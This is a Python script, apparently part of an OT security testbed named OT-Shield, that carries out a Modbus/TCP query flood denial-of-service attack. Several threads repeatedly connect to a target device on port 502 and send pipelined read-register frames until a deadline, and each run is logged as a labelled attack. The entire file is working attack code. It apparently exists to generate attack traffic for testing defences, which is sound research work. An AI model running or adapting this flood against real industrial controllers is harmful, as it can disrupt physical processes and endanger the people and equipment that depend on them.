"""Modbus/TCP query flood DoS attack."""

from __future__ import annotations

import argparse
import socket
import threading
import time

from otshield.attacks.common import (
    build_mbap_frame,
    get_source_ip,
    log_attack,
    modbus_read_pdu,
)


def _flood_worker(target_ip: str, port: int, deadline: float, counter: list[int], idx: int) -> None:
    tx_id = idx * 1000 + 1
    pdu = modbus_read_pdu(0x03, 0, 10)
    while time.monotonic() < deadline:
        try:
            sock = socket.create_connection((target_ip, port), timeout=1.0)
            sock.settimeout(0.1)
            while time.monotonic() < deadline:
                # Pipeline small bursts without blocking on every response
                burst = b"".join(build_mbap_frame(tx_id + k, 1, pdu) for k in range(8))
                tx_id += 8
                sock.sendall(burst)
                counter[idx] += 8
                try:
                    sock.recv(2048)
                except socket.timeout:
                    pass
            sock.close()
        except OSError:
            time.sleep(0.05)


def run_flood(target_ip: str, port: int, duration: float, workers: int = 4, attacker_ip: str | None = None) -> None:
    src_ip = attacker_ip or get_source_ip(target_ip)
    start_ts = time.time()
    deadline = time.monotonic() + duration
    counts = [0] * workers

    print(f"[FLOOD] Flooding {target_ip}:{port} with {workers} workers for {duration:.1f}s")
    threads = [
        threading.Thread(target=_flood_worker, args=(target_ip, port, deadline, counts, i), daemon=True)
        for i in range(workers)
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=duration + 2.0)

    end_ts = time.time()
    log_attack("flood_dos", src_ip, target_ip, start_ts, end_ts)
    print(f"[FLOOD] Finished ({end_ts - start_ts:.1f}s), sent ~{sum(counts)} requests")


def main() -> None:
    parser = argparse.ArgumentParser(description="OT-Shield Modbus flood DoS attack")
    parser.add_argument("--target", default="10.0.0.20")
    parser.add_argument("--port", type=int, default=502)
    parser.add_argument("--duration", type=float, default=30.0)
    parser.add_argument("--workers", type=int, default=4)
    parser.add_argument("--attacker-ip", default=None)
    args = parser.parse_args()
    run_flood(args.target, args.port, args.duration, args.workers, args.attacker_ip)


if __name__ == "__main__":
    main()
